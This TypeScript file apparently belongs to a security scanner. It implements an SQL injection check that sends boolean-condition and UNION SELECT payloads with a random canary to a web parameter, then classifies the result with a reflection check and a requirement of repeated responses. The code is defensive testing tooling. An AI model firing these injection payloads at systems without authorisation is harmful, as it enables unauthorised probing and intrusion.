// SQLi oracle: in-band and boolean canary only. Time-based checks are deliberately absent: they are
// DoS-adjacent and burn the rate budget. A random canary keeps the signal unique to this run.
//
// Boolean: for each context (quoted string, numeric), the TRUE condition must reproduce the baseline
// response twice and the FALSE condition must reproduce itself twice and differ from the baseline.
// In-band: a UNION SELECT that returns the canary. If the canary also shows up when it is sent as
// plain input (reflection), the result is needs_manual, because the echo explains it without SQL.
//
// Limits: a response that echoes the payload in a different encoding can look like a difference.
// That case is why the verdict needs two reproductions and a reflection check, and why a human reads
// the evidence before it becomes a confirmed finding.

import { randomBytes } from "node:crypto";
import { excerpt, requestExcerpt, setParam, targetOf, type Outcome, type OutReq, type OutRes, type ParamLocation, type Send } from "./types.ts";

export interface SqliSpec {
  request: OutReq;
  location: ParamLocation;
  param: string;
  baseline: string;
  canary?: string;
}

const CANARY = /^[a-z0-9]{6,32}$/;

export function randomCanary(): string {
  return randomBytes(8).toString("hex");
}

function norm(body: string, strip: string[]): string {
  let out = body;
  for (const s of strip) out = out.split(s).join("");
  return out;
}

function same(a: OutRes, b: OutRes, strip: string[]): boolean {
  return a.status === b.status && norm(a.body, strip) === norm(b.body, strip);
}

export async function sqliCanary(send: Send, spec: SqliSpec): Promise<Outcome> {
  const c = spec.canary ?? randomCanary();
  if (!CANARY.test(c)) throw new Error("canary must be 6-32 lowercase alphanumerics");
  const b = spec.baseline;
  let sends = 0;
  const go = async (value: string): Promise<{ req: OutReq; res: OutRes }> => {
    const req = setParam(spec.request, spec.location, spec.param, value);
    sends += 1;
    return { req, res: await send(req) };
  };

  const contexts = [
    {
      name: "string",
      t: `${b}' AND '${c}'='${c}`,
      f: `${b}' AND '${c}'='${c}x`,
    },
    { name: "numeric", t: `${b} AND 1=1`, f: `${b} AND 1=2` },
  ];
  const union = (n: number) => `${b}' UNION SELECT '${c}'${",NULL".repeat(n - 1)}-- -`;
  const reflectProbe = `${b}${c}`;
  const strip = [c, reflectProbe, ...contexts.flatMap((x) => [x.t, x.f]), union(1)];

  const base1 = await go(b);
  const base2 = await go(b);
  if (!same(base1.res, base2.res, strip)) {
    return finish(spec, "unverified", "baseline response is not stable; boolean comparison would not be reliable", null, null, null, base1.res, sends);
  }

  for (const ctx of contexts) {
    const t1 = await go(ctx.t);
    const t2 = await go(ctx.t);
    const f1 = await go(ctx.f);
    const f2 = await go(ctx.f);
    const trueMatches = same(t1.res, base1.res, strip) && same(t2.res, base1.res, strip);
    const falseDiffers = same(f1.res, f2.res, strip) && !same(f1.res, base1.res, strip);
    if (trueMatches && falseDiffers) {
      return finish(
        spec,
        "confirmed",
        `boolean signal in ${ctx.name} context: TRUE condition reproduces the baseline twice, FALSE condition differs and reproduces`,
        t1.req,
        f1.req,
        t1.res,
        f1.res,
        sends,
      );
    }
  }

  const refl = await go(reflectProbe);
  const reflected = refl.res.body.includes(c);
  for (let n = 1; n <= 4; n++) {
    const u = await go(union(n));
    if (u.res.body.includes(c)) {
      if (reflected) {
        return finish(spec, "needs_manual", "canary appears when sent as plain input too; the echo explains it, so in-band SQL is not shown", u.req, refl.req, u.res, refl.res, sends);
      }
      return finish(spec, "confirmed", `in-band signal: UNION SELECT with ${n} column(s) returns the canary, which plain input does not`, u.req, refl.req, u.res, refl.res, sends);
    }
  }

  return finish(spec, "unverified", "no boolean or in-band UNION signal in string or numeric context", null, null, null, null, sends);
}

function finish(
  spec: SqliSpec,
  result: Outcome["result"],
  reason: string,
  attack: OutReq | null,
  control: OutReq | null,
  attackRes: OutRes | null,
  controlRes: OutRes | null,
  sends: number,
): Outcome {
  return {
    kind: "sqli",
    result,
    reason,
    attack,
    control,
    target: targetOf(attack ?? spec.request, spec.param),
    evidence: {
      request_excerpt: requestExcerpt(attack),
      response_excerpt: attackRes ? excerpt(attackRes.body) : controlRes ? excerpt(controlRes.body) : "",
    },
    sends,
  };
}
